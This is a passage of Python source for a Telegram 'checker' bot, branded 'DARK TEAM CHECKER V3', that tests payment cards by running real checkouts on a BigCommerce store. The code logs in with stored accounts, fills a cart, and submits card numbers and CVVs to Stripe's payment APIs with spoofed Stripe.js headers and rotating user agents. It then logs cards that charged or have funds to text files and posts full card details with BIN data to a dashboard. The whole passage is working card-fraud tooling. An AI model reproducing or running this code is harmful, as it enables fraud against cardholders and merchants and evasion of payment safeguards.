    basic["country_emoji"] = "\U0001f3f3\ufe0f"
    basic["prepaid"] = "UNKNOWN"
    return basic

def get_decline_info(dcode, msg):
    dcode_lower = dcode.lower() if dcode else ""
    msg_lower = msg.lower() if msg else ""
    
    if "expired" in dcode_lower or "expired" in msg_lower:
        return {"type": "EXPIRED", "icon": "⏰", "title": "𝐄𝐗𝐏𝐈𝐑𝐄𝐃", "reason": "Card Expired"}
    if "insufficient" in dcode_lower or "insufficient" in msg_lower:
        return {"type": "INSUFFICIENT", "icon": "💸", "title": "𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓", "reason": "Insufficient Funds"}
    if "not_supported" in dcode_lower or "not supported" in msg_lower:
        return {"type": "DECLINED", "icon": "🚫", "title": "𝐍𝐎𝐓 𝐒𝐔𝐏𝐏𝐎𝐑𝐓𝐄𝐃", "reason": "Card not supported"}
    if "do_not_honor" in dcode_lower or "do not honor" in msg_lower:
        return {"type": "DECLINED", "icon": "🚫", "title": "𝐃𝐎 𝐍𝐎𝐓 𝐇𝐎𝐍𝐎𝐑", "reason": "Do not honor"}
    if "fraud" in dcode_lower or "fraud" in msg_lower:
        return {"type": "DECLINED", "icon": "🚫", "title": "𝐅𝐑𝐀𝐔𝐃𝐔𝐋𝐄𝐍𝐓", "reason": "Suspected fraud"}
    if "lost" in dcode_lower or "stolen" in dcode_lower:
        return {"type": "DECLINED", "icon": "🚫", "title": "𝐋𝐎𝐒𝐓/𝐒𝐓𝐎𝐋𝐄𝐍", "reason": "Lost or Stolen"}
    if "cvc" in dcode_lower or "cvv" in dcode_lower or "cvc" in msg_lower:
        return {"type": "DECLINED", "icon": "🔒", "title": "𝐈𝐍𝐕𝐀𝐋𝐈𝐃 𝐂𝐕𝐕", "reason": "Invalid CVV"}
    if "incorrect_number" in dcode_lower or "invalid_card_number" in dcode_lower:
        return {"type": "DECLINED", "icon": "❌", "title": "𝐈𝐍𝐕𝐀𝐋𝐈𝐃 𝐍𝐔𝐌𝐁𝐄𝐑", "reason": "Invalid card number"}
    if "processing_error" in dcode_lower:
        return {"type": "ERROR", "icon": "⚠️", "title": "𝐏𝐑𝐎𝐂𝐄𝐒𝐒𝐈𝐍𝐆 𝐄𝐑𝐑𝐎𝐑", "reason": "Processing error"}
    if "rate_limit" in dcode_lower:
        return {"type": "ERROR", "icon": "⏱️", "title": "𝐑𝐀𝐓𝐄 𝐋𝐈𝐌𝐈𝐓", "reason": "Rate limited"}
    if "authentication" in dcode_lower:
        return {"type": "DECLINED", "icon": "🔐", "title": "𝐀𝐔𝐓𝐇 𝐑𝐄𝐐𝐔𝐈𝐑𝐄𝐃", "reason": "3D Secure required"}
    
    if dcode_lower or msg_lower:
        real_reason = msg if msg else dcode if dcode else "Declined"
        return {"type": "DECLINED", "icon": "🚫", "title": "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃", "reason": real_reason}
    
    return {"type": "DECLINED", "icon": "❓", "title": "𝐔𝐍𝐊𝐍𝐎𝐖𝐍", "reason": "Unknown error"}

# ═══════════════════════════════════════════════════════════════════
# SAVE FUNCTIONS
# ═══════════════════════════════════════════════════════════════════

def save_charged(cc, mon, year, cvv, order_id="N/A", amount="N/A"):
    script_dir = os.path.dirname(os.path.abspath(__file__))
    filepath = os.path.join(script_dir, "charged.txt")
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"[{timestamp}] {cc}|{mon}|{year}|{cvv} | Order: {order_id} | Amount: {amount}\n"
    try:
        with open(filepath, "a", encoding="utf-8") as f:
            f.write(line)
    except:
        pass

def save_insufficient(cc, mon, year, cvv, reason="Insufficient"):
    script_dir = os.path.dirname(os.path.abspath(__file__))
    filepath = os.path.join(script_dir, "insufficient.txt")
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"[{timestamp}] {cc}|{mon}|{year}|{cvv} | Reason: {reason}\n"
    try:
        with open(filepath, "a", encoding="utf-8") as f:
            f.write(line)
    except:
        pass

def save_skipped(card_line, reason="Invalid format"):
    script_dir = os.path.dirname(os.path.abspath(__file__))
    filepath = os.path.join(script_dir, "skipped.txt")
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"[{timestamp}] {card_line.strip()} | Reason: {reason}\n"
    try:
        with open(filepath, "a", encoding="utf-8") as f:
            f.write(line)
    except:
        pass


# ═══════════════════════════════════════════════════════════════════
# CHECKOUT FUNCTIONS
# ═══════════════════════════════════════════════════════════════════

async def bc_login(session, login_email=None, login_password=None):
    try:
        r0 = await session.get(SITE_URL)
        if r0.status_code == 403:
            return False
        if r0.status_code == 429:
            anti_flood.on_rate_limit()
            await asyncio.sleep(15)
            r0 = await session.get(f"{SITE_URL}/checkout", headers={"Accept": "text/html"})
            if r0.status_code == 429:
                return False
        r1 = await session.get(f"{SITE_URL}/login.php")
        if r1.status_code == 403:
            return False
        soup = BeautifulSoup(r1.text, "html.parser")
        tok = soup.find("input", {"name": "authenticity_token"})
        form_token = tok.get("value", "") if tok else ""
        r2 = await session.post(
            f"{SITE_URL}/login.php",
            headers={"Content-Type": "application/x-www-form-urlencoded",
                     "Referer": f"{SITE_URL}/login.php", "Origin": SITE_URL},
            data={"login_email": login_email or SITE_ACCOUNTS[0]["email"], "login_pass": login_password or SITE_ACCOUNTS[0]["password"],
                  "authenticity_token": form_token, "action": "check_login"}
        )
        final_url = str(r2.url)
        if "account.php" in final_url or "Sign Out" in r2.text or "sign-out" in r2.text.lower():
            anti_flood.on_success()
            return True
        return False
    except Exception as e:
        anti_flood.on_failure()
        return False

async def add_to_cart(session):
    try:
        await session.get(f"{SITE_URL}/cart.php?action=empty", headers={"Referer": SITE_URL})
        
        try:
            cart_check = await session.get(
                f"{SITE_URL}/api/storefront/carts",
                headers={"Accept": "application/json", "Origin": SITE_URL})
            if cart_check.status_code == 200:
                existing = cart_check.json()
                for c in existing:
                    cid = c.get("id", "")
                    if cid:
                        await session.delete(
                            f"{SITE_URL}/api/storefront/carts/{cid}",
                            headers={"Accept": "application/json", "Origin": SITE_URL})
        except:
            pass

        prod_r = await session.get(f"{SITE_URL}{PRODUCT_URL}")
        if prod_r.status_code != 200:
            return False
        
        soup = BeautifulSoup(prod_r.text, "html.parser")
        pid_el = soup.find("input", {"name": "product_id"})
        product_id = pid_el.get("value") if pid_el else None
        
        if not product_id:
            match = re.search(r'"product_id"\s*:\s*(\d+)', prod_r.text)
            if match:
                product_id = match.group(1)
        
        if not product_id:
            match = re.search(r'product_id=(\d+)', prod_r.text)
            if match:
                product_id = match.group(1)
        
        if not product_id:
            return False

        color_option_id = None
        color_value_id = None
        
        for inp in soup.find_all("input", {"type": "radio"}):
            label = inp.find_next("span")
            if label and PRODUCT_COLOR.lower() in label.get_text().lower():
                color_option_id = inp.get("name", "").replace("attribute[", "").replace("]", "")
                color_value_id = inp.get("value")
                break
        
        if not color_option_id:
            for sel in soup.find_all("select"):
                for opt in sel.find_all("option"):
                    if PRODUCT_COLOR.lower() in opt.get_text().lower():
                        color_option_id = sel.get("name", "").replace("attribute[", "").replace("]", "")
                        color_value_id = opt.get("value")
                        break

        if not color_option_id:
            color_option_id = "113"
            color_value_id = "98"

        add_data = {"action": "add", "product_id": product_id, "qty[]": "1"}
        if color_option_id and color_value_id:
            add_data[f"attribute[{color_option_id}]"] = color_value_id

        add_r = await session.post(
            f"{SITE_URL}/cart.php",
            headers={"Content-Type": "application/x-www-form-urlencoded",
                     "Referer": f"{SITE_URL}{PRODUCT_URL}", "Origin": SITE_URL},
            data=add_data
        )
        
        if add_r.status_code in [200, 301, 302]:
            cart_verify = await session.get(
                f"{SITE_URL}/api/storefront/carts",
                headers={"Accept": "application/json"})
            if cart_verify.status_code == 200:
                carts = cart_verify.json()
                if carts and len(carts) > 0:
                    items = carts[0].get("lineItems", {}).get("physicalItems", [])
                    if items and len(items) > 0:
                        return True
        
        add_r2 = await session.post(
            f"{SITE_URL}/cart.php",
            headers={"Content-Type": "application/x-www-form-urlencoded",
                     "Referer": f"{SITE_URL}{PRODUCT_URL}", "Origin": SITE_URL},
            data={"action": "add", "product_id": product_id, "attribute[113]": "98", "qty[]": "1"}
        )
        if add_r2.status_code in [200, 301, 302]:
            cart_verify2 = await session.get(
                f"{SITE_URL}/api/storefront/carts",
                headers={"Accept": "application/json"})
            if cart_verify2.status_code == 200:
                carts2 = cart_verify2.json()
                if carts2 and len(carts2) > 0:
                    items2 = carts2[0].get("lineItems", {}).get("physicalItems", [])
                    if items2 and len(items2) > 0:
                        return True
        
        return False
    except Exception as e:
        return False

async def stripe_create_pm(session, cc, mon, year, cvv, name):
    try:
        if len(year) == 2:
            year_full = "20" + year
        else:
            year_full = year
        
        data = (
            f"type=card&card[number]={cc}&card[cvc]={cvv}"
            f"&card[exp_month]={int(mon)}&card[exp_year]={int(year_full)}"
            f"&billing_details[name]={name}"
            f"&key={STRIPE_PK}"
        )
        
        headers = {
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": "https://js.stripe.com",
            "Referer": "https://js.stripe.com/",
            "User-Agent": anti_flood.get_random_ua(),
        }
        
        if STRIPE_ACCOUNT:
            headers["Stripe-Account"] = STRIPE_ACCOUNT
        
        r = await session.post(
            "https://api.stripe.com/v1/payment_methods",
            headers=headers,
            data=data
        )
        
        resp = r.json()
        
        if r.status_code == 200 and resp.get("id"):
            return {"ok": True, "pm_id": resp["id"]}
        
        err = resp.get("error", {})
        code = err.get("code", "")
        decline_code = err.get("decline_code", "")
        message = err.get("message", "Unknown error")
        
        is_decline = code in ["card_declined", "expired_card", "incorrect_cvc", 
                              "incorrect_number", "invalid_card_number"] or decline_code
        
        return {
            "ok": False, "declined": is_decline,
            "code": code, "decline_code": decline_code,
            "message": message, "raw_response": resp
        }
    except Exception as e:
        return {"ok": False, "declined": False, "message": str(e), "raw_response": {}}

async def stripe_confirm_pi(session, client_secret, pm_id):
    try:
        pi_id = client_secret.split("_secret_")[0]
        
        data = (
            f"payment_method={pm_id}"
            f"&expected_payment_method_type=card"
            f"&client_secret={client_secret}"
            f"&key={STRIPE_PK}"
        )
        
        headers = {
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": "https://js.stripe.com",
            "Referer": "https://js.stripe.com/",
            "User-Agent": anti_flood.get_random_ua(),
        }
        
        if STRIPE_ACCOUNT:
            headers["Stripe-Account"] = STRIPE_ACCOUNT
        
        r = await session.post(
            f"https://api.stripe.com/v1/payment_intents/{pi_id}/confirm",
            headers=headers,
            data=data
        )
        
        resp = r.json()
        
        if r.status_code == 200:
            status = resp.get("status", "")
            if status in ["succeeded", "processing", "requires_capture"]:
                return {"ok": True, "status": status, "pi": resp}
            elif status == "requires_action":
                return {"ok": False, "declined": True, "status": status,
                        "code": "authentication_required", "decline_code": "authentication_required",
                        "message": "3D Secure required", "pi": resp}
            else:
                err = resp.get("last_payment_error", {})
                return {"ok": False, "declined": True, "status": status,
                        "code": err.get("code", ""), "decline_code": err.get("decline_code", ""),
                        "message": err.get("message", f"Status: {status}"), "pi": resp}
        
        err = resp.get("error", {})
        return {
            "ok": False, "declined": True, "status": "failed",
            "code": err.get("code", ""), "decline_code": err.get("decline_code", ""),
            "message": err.get("message", "Confirm failed"), "pi": resp
        }
    except Exception as e:
        return {"ok": False, "declined": False, "status": "error", "message": str(e), "pi": {}}

async def do_checkout(session, cc, mon, year, cvv, info):
    """Full checkout flow with semaphore for rate limiting"""
    async with checkout_semaphore:
        try:
            carts_r = await session.get(
                f"{SITE_URL}/api/storefront/carts",
                headers=sf_headers(session))
            if carts_r.status_code != 200:
                return None
            carts = carts_r.json()
            if not carts:
                return None

            cart_id = carts[0]["id"]
            phys = carts[0].get("lineItems", {}).get("physicalItems", [])
            phys_ids = [i["id"] for i in phys]

            co_r = await session.get(
                f"{SITE_URL}/api/storefront/checkouts/{cart_id}?include=customer",
                headers=sf_headers(session))
            customer_id = str(co_r.json().get("customer", {}).get("id", "0")) if co_r.status_code == 200 else "0"

            if not phys:
                return None
            item_list = [{"itemId": i["id"], "quantity": i["quantity"]} for i in phys]
            cons_r = await session.post(
                f"{SITE_URL}/api/storefront/checkouts/{cart_id}/consignments"
                "?include=consignments.availableShippingOptions",
                headers=sf_headers(session, {"Content-Type": "application/json"}),
                json=[{"shippingAddress": {
                    "firstName": info["first"], "lastName": info["last"],
                    "email": info["email"], "phone": info["phone"],
                    "address1": info["add1"], "address2": "",
                    "city": info["city"], "stateOrProvinceCode": info["state"],
                    "postalCode": info["zip"], "countryCode": "US",
                    "shouldSaveAddress": False,
                }, "lineItems": item_list}]
            )
            if cons_r.status_code not in [200, 201]:
                await asyncio.sleep(0.8)
                cons_r = await session.post(
                    f"{SITE_URL}/api/storefront/checkouts/{cart_id}/consignments"
                    "?include=consignments.availableShippingOptions",
                    headers=sf_headers(session, {"Content-Type": "application/json"}),
                    json=[{"shippingAddress": {
                        "firstName": info["first"], "lastName": info["last"],
                        "email": info["email"], "phone": info["phone"],
                        "address1": info["add1"], "address2": "",
                        "city": info["city"], "stateOrProvinceCode": info["state"],
                        "postalCode": info["zip"], "countryCode": "US",
                        "shouldSaveAddress": False,
                    }, "lineItems": item_list}]
                )
                if cons_r.status_code not in [200, 201]:
                    return None
            cons_data = cons_r.json()

            consigs = cons_data.get("consignments", [])
            if consigs:
                cons_id = consigs[0]["id"]
                available = consigs[0].get("availableShippingOptions", [])
                if available:
                    available_sorted = sorted(available, key=lambda o: o.get("cost", 9999))
                    chosen = available_sorted[0]
                    await session.put(
                        f"{SITE_URL}/api/storefront/checkouts/{cart_id}/consignments/{cons_id}",
                        headers=sf_headers(session, {"Content-Type": "application/json"}),
                        json={"shippingOptionId": chosen["id"]}
                    )

            await session.post(
                f"{SITE_URL}/api/storefront/checkouts/{cart_id}/billing-address",
                headers=sf_headers(session, {"Content-Type": "application/json"}),
                json={
                    "firstName": info["first"], "lastName": info["last"],
                    "email": info["email"], "phone": info["phone"],
                    "address1": info["add1"], "address2": "",
                    "city": info["city"], "stateOrProvinceCode": info["state"],
                    "postalCode": info["zip"], "countryCode": "US",
                    "shouldSaveAddress": False,
                }
            )

            await asyncio.sleep(0.8)

            upe_r = await session.get(
                f"{SITE_URL}/api/storefront/payments/stripeupe?cartId={cart_id}&method=card",
                headers=sf_headers(session, {
                    "Accept": "application/vnd.bc.v1+json",
                    "X-API-INTERNAL": "This API endpoint is for internal use only and may change in the future",
                })
            )
            if upe_r.status_code != 200:
                return {"status": "error", "message": f"stripeupe: {upe_r.status_code}",
                        "stripe_response": {"error": f"HTTP {upe_r.status_code}"}, "response": {"error": upe_r.text[:500]}}

            pi_cs = upe_r.json().get("clientToken", "")
            if not pi_cs:
                return {"status": "error", "message": "No PI client_secret",
                        "stripe_response": upe_r.json(), "response": upe_r.json()}

            name = f"{info['first']} {info['last']}"
            pm_result = await stripe_create_pm(session, cc, mon, year, cvv, name)

            if not pm_result.get("ok"):
                if pm_result.get("declined"):
                    return {"status": "declined",
                            "message": pm_result.get("message", "Card declined"),
                            "code": pm_result.get("code", ""),
                            "decline_code": pm_result.get("decline_code", ""),
                            "stripe_response": pm_result.get("raw_response", {}),
                            "response": pm_result.get("raw_response", {})}
                return {"status": "error", "message": pm_result.get("message", "PM failed"),
                        "stripe_response": pm_result.get("raw_response", {}),
                        "response": pm_result.get("raw_response", {})}

            pm_id = pm_result["pm_id"]
            confirm_result = await stripe_confirm_pi(session, pi_cs, pm_id)

            if not confirm_result.get("ok") and confirm_result.get("declined"):
                return {
                    "status": "declined",
                    "message": confirm_result.get("message", "Card declined"),
                    "code": confirm_result.get("code", ""),
                    "decline_code": confirm_result.get("decline_code", ""),
                    "stripe_response": confirm_result.get("pi", {}),
                    "response": confirm_result.get("pi", {}),
                }

            pi_status = confirm_result.get("status", "") if confirm_result else ""
            pi_ok = confirm_result.get("ok", False) if confirm_result else False
            pi_data = confirm_result.get("pi", {})

            if pi_ok and pi_status in ["succeeded", "processing", "requires_capture"]:
                return {
                    "status": "charged",
                    "order_id": "PI_" + pi_data.get("id", "unknown")[:20] if pi_data else "N/A",
                    "response": pi_data,
                    "stripe_response": pi_data,
                    "amount": 500
                }

            order_r = await session.post(
                f"{SITE_URL}/internalapi/v1/checkout/order",
                headers={
                    "Accept": "application/json, text/plain, */*",
                    "Content-Type": "application/json",
                    "X-XSRF-TOKEN": session.cookies.get("XSRF-TOKEN", ""),
                    "X-SF-CSRF-TOKEN": session.cookies.get("SF-CSRF-TOKEN", ""),
                    "Origin": SITE_URL,
                    "Referer": f"{SITE_URL}/checkout",
                    "User-Agent": anti_flood.get_random_ua(),
                    "X-Checkout-SDK-Version": "1.894.1",
                },
                json={"cartId": cart_id, "customerMessage": ""}
            )
            
            if order_r.status_code == 429:
                anti_flood.on_rate_limit()
                await asyncio.sleep(15)
                order_r = await session.post(
                    f"{SITE_URL}/internalapi/v1/checkout/order",
                    headers={
                        "Accept": "application/json, text/plain, */*",
                        "Content-Type": "application/json",
                        "X-XSRF-TOKEN": session.cookies.get("XSRF-TOKEN", ""),
                        "X-SF-CSRF-TOKEN": session.cookies.get("SF-CSRF-TOKEN", ""),
                        "Origin": SITE_URL,
                        "Referer": f"{SITE_URL}/checkout",
                        "User-Agent": anti_flood.get_random_ua(),
                        "X-Checkout-SDK-Version": "1.894.1",
                    },
                    json={"cartId": cart_id, "customerMessage": ""}
                )

            if order_r.status_code not in [200, 201, 202]:
                return {"status": "error", "message": f"Order create: {order_r.status_code}",
                        "stripe_response": confirm_result.get("pi", {}), "response": {"http": order_r.status_code, "body": order_r.text[:500]}}

            od = order_r.json()
            order_id = od.get("data", {}).get("order", {}).get("orderId") or od.get("orderId") or od.get("id")
            order_token = od.get("data", {}).get("order", {}).get("token", "")

            od_r = await session.get(
                f"{SITE_URL}/api/storefront/orders/{order_id}"
                "?include=payments,lineItems.physicalItems.options",
                headers=sf_headers(session, {"Accept": "application/vnd.bc.v1+json"})
            )
            od_d = od_r.json() if od_r.status_code == 200 else {}

            ba = od_d.get("billingAddress", {})
            billing_addr = {
                "city": ba.get("city", info["city"]), "country_code": "US", "country": "United States",
                "first_name": ba.get("firstName", info["first"]), "last_name": ba.get("lastName", info["last"]),
                "state_code": ba.get("stateOrProvinceCode", info["state"]),
                "state": ba.get("stateOrProvince", info["state"]),
                "street_1": ba.get("address1", info["add1"]), "zip": ba.get("postalCode", info["zip"]),
                "email": ba.get("email", info["email"]),
            }

            items = []
            for i, item in enumerate(od_d.get("lineItems", {}).get("physicalItems", [])):
                price = item.get("salePrice", item.get("listPrice", 5.0))
                pc = to_cents(price)
                code = phys_ids[i] if i < len(phys_ids) else cart_id
                items.append({"code": code, "variant_id": item.get("variantId", 83),
                              "name": item.get("name", "Spudnik ID Plate"), "price": pc,
                              "unit_price": pc, "quantity": item.get("quantity", 1), "sku": item.get("sku", PRODUCT_SKU)})
            
            if not items:
                code = phys_ids[0] if phys_ids else cart_id
                items = [{"code": code, "variant_id": 83, "name": "Spudnik ID Plate",
                          "price": 500, "unit_price": 500, "quantity": 1, "sku": PRODUCT_SKU}]

            shipping_addr = {
                "city": info["city"], "country_code": "US", "country": "United States",
                "first_name": info["first"], "last_name": info["last"],
                "state_code": info["state"], "state": info["state"],
                "street_1": info["add1"], "zip": info["zip"],
            }

            totals = {
                "grand_total": to_cents(od_d.get("orderAmount", od_d.get("orderAmountAsInteger", 500))),
                "handling": 0,
                "shipping": to_cents(od_d.get("shippingCostTotal", 0)),
                "subtotal": to_cents(od_d.get("baseAmount", 5.0)),
                "tax": to_cents(od_d.get("taxTotal", 0)),
            }
            if "orderAmountAsInteger" in od_d and totals["grand_total"] != od_d["orderAmountAsInteger"]:
                totals["grand_total"] = od_d["orderAmountAsInteger"]

            jwt_r = await session.get(
                f"{SITE_URL}/api/storefront/payments/auth-token",
                headers=sf_headers(session, {"Accept": "application/json"}),
                params={"order_id": order_id}
            )
            if jwt_r.status_code != 200:
                return {"status": "error", "message": f"JWT: {jwt_r.status_code}", "order_id": order_id,
                        "stripe_response": confirm_result.get("pi", {}), "response": {"jwt_error": jwt_r.text[:300]}}

            jwt_token = jwt_r.json().get("auth_token", "")
            if not jwt_token:
                return {"status": "error", "message": "No auth_token", "order_id": order_id,
                        "stripe_response": confirm_result.get("pi", {}), "response": jwt_r.json()}

            notify_url = f"https://internalapi-{STORE_ID}.mybigcommerce.com/internalapi/v1/checkout/order/{order_id}/payment"
            return_url = f"https://payments.bigcommerce.com/pay/external/store/{STORE_ID}/order/ORDER_ID/provider/stripeupe/return"

            payment_body = {
                "customer": {"geo_ip_country_code": "US", "id": customer_id, "session_token": ""},
                "notify_url": notify_url,
                "order": {
                    "billing_address": billing_addr, "coupons": [], "currency": "USD",
                    "id": str(order_id), "items": items, "shipping": [{"method": "Flat rate"}],
                    "shipping_address": shipping_addr, "token": order_token, "totals": totals,
                },
                "payment": {
                    "gateway": "stripeupe", "notify_url": notify_url, "return_url": return_url,
                    "vault_payment_instrument": False, "set_as_default_stored_instrument": False,
                    "method": "card", "cart_id": cart_id,
                    "credit_card_token": {"token": pi_cs}, "confirm": False,
                },
                "store": {"hash": STORE_HASH, "id": STORE_ID, "name": STORE_NAME},
            }

            pay_r = await session.post(
                "https://payments.bigcommerce.com/api/public/v1/orders/payments",
                headers={
                    "Authorization": jwt_token, "Content-Type": "application/json",
                    "Accept": "application/json", "Origin": SITE_URL, "Referer": f"{SITE_URL}/",
                    "User-Agent": anti_flood.get_random_ua(),
                },
                json=payment_body
            )

            try:
                raw = pay_r.json()
            except:
                raw = {"raw_text": pay_r.text[:1000]}

            if pi_ok and pi_status in ["succeeded", "processing", "requires_capture"]:
                return {"status": "charged", "order_id": order_id, "response": raw,
                        "stripe_response": confirm_result.get("pi", {}), "amount": totals["grand_total"]}

            if pay_r.status_code in [200, 201, 202]:
                return {"status": "charged", "order_id": order_id, "response": raw,
                        "stripe_response": confirm_result.get("pi", {}), "amount": totals["grand_total"]}
            elif pay_r.status_code == 402:
                if isinstance(raw, dict):
                    errors = raw.get("errors", [])
                    reason = errors[0].get("message", "Declined") if errors else raw.get("title", "Declined")
                else:
                    reason = str(raw)[:200]
                return {"status": "declined", "message": reason, "order_id": order_id,
                        "response": raw, "stripe_response": confirm_result.get("pi", {})}
            elif pay_r.status_code == 400:
                if isinstance(raw, dict):
                    errors = raw.get("errors", [])
                    reason = errors[0].get("message", "Bad Request") if errors else raw.get("title", "Bad Request")
                else:
                    reason = str(raw)[:200]
                return {"status": "declined", "message": reason, "order_id": order_id,
                        "response": raw, "stripe_response": confirm_result.get("pi", {})}
            else:
                msg = f"HTTP {pay_r.status_code}"
                if isinstance(raw, dict):
                    errors = raw.get("errors", [])
                    msg += f": {errors[0].get('message','') if errors else raw.get('title','')}"
                return {"status": "error", "message": msg, "order_id": order_id,
                        "response": raw, "stripe_response": confirm_result.get("pi", {})}
        except Exception as e:
            return {"status": "error", "message": str(e), "stripe_response": {}, "response": {}}


# ═══════════════════════════════════════════════════════════════════
# 💎 PREMIUM LIVE DASHBOARD
# ═══════════════════════════════════════════════════════════════════

async def update_live_dashboard(bot, chat_id, msg_id, user_state, current_cc=None, status_text="Processing..."):
    try:
        stats = user_state["stats"]
        start_time = user_state["start_time"]
        checking_active = user_state["checking_active"]
        stop_requested = user_state["stop_requested"]
        
        elapsed = (datetime.now() - start_time).total_seconds() if start_time else 0
        hrs, rem = divmod(int(elapsed), 3600)
        mins, secs = divmod(rem, 60)
        pct = min(100, int((stats["checked"] / stats["total"]) * 100)) if stats["total"] > 0 else 0
        rate = stats["checked"] / elapsed if elapsed > 0 else 0
        remaining = max(0, stats["total"] - stats["checked"])
        eta_secs = remaining / rate if rate > 0 else 0
        eta_mins, eta_s = divmod(int(eta_secs), 60)
        
        success_rate = get_success_rate(stats)
        live_rate = get_live_rate(stats)
        
        if checking_active:
            status_main = "⚡ 𝗖𝗛𝗘𝗖𝗞𝗜𝗡𝗚 𝗜𝗡 𝗣𝗥𝗢𝗚𝗥𝗘𝗦𝗦"
            status_icon = "🟢"
        elif stop_requested:
            status_main = "🛑 𝗦𝗧𝗢𝗣𝗣𝗘𝗗 𝗕𝗬 𝗨𝗦𝗘𝗥"
            status_icon = "🔴"
        else:
            status_main = "✨ 𝗖𝗢𝗠𝗣𝗟𝗘𝗧𝗘𝗗"
            status_icon = "🏆"

        cc_display = mask_card(current_cc) if current_cc else "━━━━━━━━━━━━"
        bar = progress_bar(pct)
        card_brand = get_card_brand(current_cc) if current_cc else "⬜ N/A"

        text = f"""<b>{status_icon} {status_main}</b>
<i>┊ {status_text}</i>

╔═══════════════════════════════════╗
║  💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 𝗩𝟯
╚═══════════════════════════════════╝

┌──「 💳 𝗖𝗨𝗥𝗥𝗘𝗡𝗧 𝗖𝗔𝗥𝗗 」──┐
│ ⤷ <code>{cc_display}</code>
│ ⤷ {card_brand}
└━━━━━━━━━━━━━━━━━━━━━━━━┘

┌──「 📊 𝗣𝗥𝗢𝗚𝗥𝗘𝗦𝗦 」──┐
│ [{bar}] <b>{pct}%</b>
│ 📋 Checked: <b>{stats['checked']}</b> / <b>{stats['total']}</b>
│ 📦 Remaining: <b>{remaining}</b>
└━━━━━━━━━━━━━━━━━━━━━━━━┘

┌──「 🏆 𝗥𝗘𝗦𝗨𝗟𝗧𝗦 」──┐
│ ✅ Charged:      <b>{stats['charged']}</b>
│ 💸 Insufficient: <b>{stats['insufficient']}</b>
│ ❌ Declined:     <b>{stats['declined']}</b>
│ ⚠️ Skipped:      <b>{stats.get('skipped', 0)}</b>
└━━━━━━━━━━━━━━━━━━━━━━━━┘

┌──「 ⚡ 𝗣𝗘𝗥𝗙𝗢𝗥𝗠𝗔𝗡𝗖𝗘 」──┐
│ ⏱ Time: <b>{hrs:02d}:{mins:02d}:{secs:02d}</b>
│ 🚀 Speed: <b>{rate:.2f}</b> c/s
│ 📍 ETA: <b>{eta_mins}m {eta_s}s</b>
│ 🎯 Hit Rate: <b>{success_rate:.1f}%</b>
│ 💰 Live Rate: <b>{live_rate:.1f}%</b>
└━━━━━━━━━━━━━━━━━━━━━━━━┘

<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""

        keyboard = [
            [InlineKeyboardButton("🛑 𝗦𝗧𝗢𝗣", callback_data=f"stop_check_{chat_id}"),
             InlineKeyboardButton("🔄 𝗥𝗘𝗙𝗥𝗘𝗦𝗛", callback_data=f"refresh_dashboard_{chat_id}")],
            [InlineKeyboardButton(f"✅ Charged ({stats['charged']})", callback_data=f"show_charged_{chat_id}"),
             InlineKeyboardButton(f"💸 Insuff ({stats['insufficient']})", callback_data=f"show_insufficient_{chat_id}")],
            [InlineKeyboardButton(f"❌ Declined ({stats['declined']})", callback_data=f"show_declined_{chat_id}"),
             InlineKeyboardButton(f"📊 𝗦𝗧𝗔𝗧𝗦", callback_data=f"show_full_stats_{chat_id}")]
        ]

        try:
            await edit_telegram_message_with_rate_limit(bot, chat_id, msg_id, text,
                parse_mode=ParseMode.HTML, reply_markup=InlineKeyboardMarkup(keyboard))
        except:
            pass
    except:
        pass

# ═══════════════════════════════════════════════════════════════════
# 💎 PREMIUM RESPONSE FORMATTER
# ═══════════════════════════════════════════════════════════════════

async def send_detailed_response(bot, chat_id, cc, mon, year, cvv, result):
    s = result.get("status", "error")
    brand = get_card_brand(cc)
    masked = mask_card(cc)
    bin_info = await lookup_bin_api(cc[:6])
    
    if s == "charged":
        order_id = result.get("order_id", "N/A")
        amount = result.get("amount", 500)
        if isinstance(amount, int) and amount > 100:
            amount_str = f"${amount/100:.2f}"
        else:
            amount_str = f"${TOTAL_AMOUNT:.2f}"
        
        text = f"""<b>✅ 𝐂𝐇𝐀𝐑𝐆𝐄𝐃 𝐒𝐔𝐂𝐂𝐄𝐒𝐒𝐅𝐔𝐋𝐋𝐘! 💰</b>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
💳 Card: <code>{cc}|{mon}|{year}|{cvv}</code>
🏷️ Brand: {brand}
💰 Amount: <b>{amount_str}</b>
🧾 Order: <code>{order_id}</code>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
🏦 <b>𝗕𝗜𝗡 𝗜𝗡𝗙𝗢:</b>
┣ 🏷️ Brand: <b>{bin_info['brand']}</b>
┣ 💳 Type: <b>{bin_info['type']}</b>
┣ ⭐ Level: <b>{bin_info['level']}</b>
┣ 🏦 Bank: <b>{bin_info['bank']}</b>
┣ {bin_info.get('country_emoji', '🏳️')} Country: <b>{bin_info['country']}</b>
┣ 💰 Currency: <b>{bin_info.get('currency', 'USD')}</b>
┗ 💳 Prepaid: <b>{bin_info.get('prepaid', 'N/A')}</b>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""
    else:
        dcode = result.get("decline_code", "") or result.get("code", "")
        msg = result.get("message", "Unknown")
        decline_info = get_decline_info(dcode, msg)
        
        text = f"""<b>{decline_info['icon']} {decline_info['title']}</b>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
💳 Card: <code>{cc}|{mon}|{year}|{cvv}</code>
🏷️ Brand: {brand}
❌ Reason: {decline_info['reason']}
🔑 Code: <code>{dcode if dcode else 'N/A'}</code>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
